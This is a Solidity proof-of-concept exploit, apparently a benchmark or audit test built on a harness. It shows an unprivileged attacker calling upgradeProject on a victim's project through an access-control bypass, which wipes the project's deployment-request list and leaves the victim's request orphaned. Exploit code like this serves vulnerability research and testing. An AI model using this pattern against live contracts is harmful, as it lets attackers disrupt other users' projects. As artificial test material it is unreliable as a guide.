// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_270_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xBAD);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "base64ProposalData";
        string memory url = "https://example.com";

        // Victim legitimately creates a project with a deployment request.
        vm.prank(victim);
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);
        assertTrue(requestID != bytes32(0), "deployment request not created");

        (, , bytes32[] memory beforeList) = blueprint.getProjectInfo(pid);
        assertEq(beforeList.length, 1, "expected one deployment request");
        assertEq(beforeList[0], requestID, "unexpected requestID");

        // Attacker (unprivileged) resets the victim's project state.
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: project's deployment request linkage is wiped.
        (, , bytes32[] memory afterList) = blueprint.getProjectInfo(pid);
        assertEq(afterList.length, 0, "project deployment request was not reset");

        // The victim's request still exists but is now orphaned from the project.
        (BlueprintCore.Status st, ) = blueprint.requestDeploymentStatus(requestID);
        assertTrue(st != BlueprintCore.Status.Init, "request should still exist");
    }
}
